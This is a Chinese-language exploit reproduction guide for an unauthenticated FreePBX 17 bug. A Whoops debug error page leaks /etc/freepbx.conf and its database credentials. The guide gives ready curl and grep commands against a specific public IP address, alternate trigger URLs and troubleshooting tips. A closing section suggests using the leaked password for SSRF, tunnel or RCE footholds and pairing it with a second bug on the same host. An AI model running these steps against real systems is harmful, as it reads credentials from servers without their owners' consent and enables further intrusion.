# FreePBX 17 Whoops 500 页未授权泄露 /etc/freepbx.conf 与数据库凭据

## 一句话
FreePBX 17 的 Web 入口在 PHP 环境异常时抛出未捕获异常，Whoops 详细错误页把
堆栈帧所引用文件的**完整源码**渲染出来 —— 其中就包括 `/etc/freepbx.conf`，
于是匿名访问者直接读到明文数据库账号口令。

## 前置条件
1. 目标 FreePBX 17 Web（80 或 443）公网可达，无需任何账号 / Cookie / Token。
2. Web 侧 PHP 运行环境存在缺失或异常（本例为 `pdo_mysql` 扩展未装），
   使 bootstrap 阶段即抛出未捕获异常。
3. FreePBX 的 Whoops debug 页未被关闭（默认安装即开启）。

> 网络注意：本次目标直连才通。经平台出口代理访问该 IP 会返回**伪造的 502**，
> 会被误判成“打不开”。必须 `curl --noproxy '*'`。

## 复现步骤

### 1. 触发异常（主判据）
```bash
curl -s --noproxy '*' -D hdr.txt -o config500.html \
     http://208.97.227.57/admin/config.php
head -1 hdr.txt            # HTTP/1.1 500 Internal Server Error
wc -c config500.html       # 95589
```

判据：
- 状态码 **500**
- 响应体是 Whoops PrettyPageHandler 的完整错误页（数万字节）
- 页首异常信息形如：
  `Error: Undefined constant PDO::MYSQL_ATTR_INIT_COMMAND in file /var/www/html/admin/libraries/BMO/Database.class.php on line 126`

等价触发入口（同一 bootstrap，缺哪一个就试另一个）：
```
/admin/            /admin/index.php
/admin/ajax.php    /ucp/
```

### 2. 定位泄露的配置文件源码块
Whoops 的堆栈里每个“引用文件”帧都带 `<pre class="code-block">` 源码回显。
本目标堆栈第 4 帧为 `require_once() /etc/freepbx.conf:12`。

```bash
grep -n 'freepbx.conf' config500.html
grep -n -A40 'AMPDBUSER' config500.html
```

页面 BLOCK 3 原文（口令已脱敏）：
```php
<?php
// This file was generated at 2026-04-09T18:52:44+00:00
$amp_conf["AMPDBUSER"] = "freepbxuser";
$amp_conf["AMPDBPASS"] = "<REDACTED>";
$amp_conf["AMPDBHOST"] = "localhost";
$amp_conf["AMPDBPORT"] = "3306";
$amp_conf["AMPDBNAME"] = "asterisk";
...
```

### 3. 同页顺带泄露
- Web 根绝对路径：`/var/www/html/admin`
- FreePBX BMO 框架完整调用栈（类名 / 文件 / 行号），可直接用于源码对照
- 配置文件生成时间戳（判断部署时间与是否重装）
- PHP 扩展缺失清单（第一条异常即为 PDO 常量未定义）

## 判据汇总
| 现象 | 结论 |
|---|---|
| 500 + Whoops 页 + `freepbx.conf:NN` 帧 | 命中，可读配置文件全文 |
| 500 + 通用 Internal Server Error | Whoops 关闭，不成立 |
| 200 + 正常登录页 | pdo_mysql 正常，本路径不成立 |
| 502 / 连接重置 | 走了代理，`--noproxy '*'` 重试 |

## 后续利用方向
- DB 为 `localhost:3306`，**先确认 3306 是否对外**；多数 PBX 只监听回环，
  不能假定账号口令等于可远程接入。
- 若 DB 不可直连，用它去核验内部 SSRF / tunnel / RCE 落点，或回到
  `/admin/modules/` 的 Options Indexes（同主机另一条独立漏洞）取源码审计。
- `AMPDBUSER` 为 FreePBX 默认用户名；口令明文即为本条的真正价值。

## 失败排查
1. 502：代理问题，不是目标问题。
2. 只 500 无细节：`display_errors` / Whoops 关闭。
3. 页面大但 grep 不到 AMPDB：换 `/ucp/` 再触发，或沿堆栈找第一个 `require` 的配置文件。
4. HTTPS 与 HTTP 行为不同：两个 scheme 与端口各试一次。
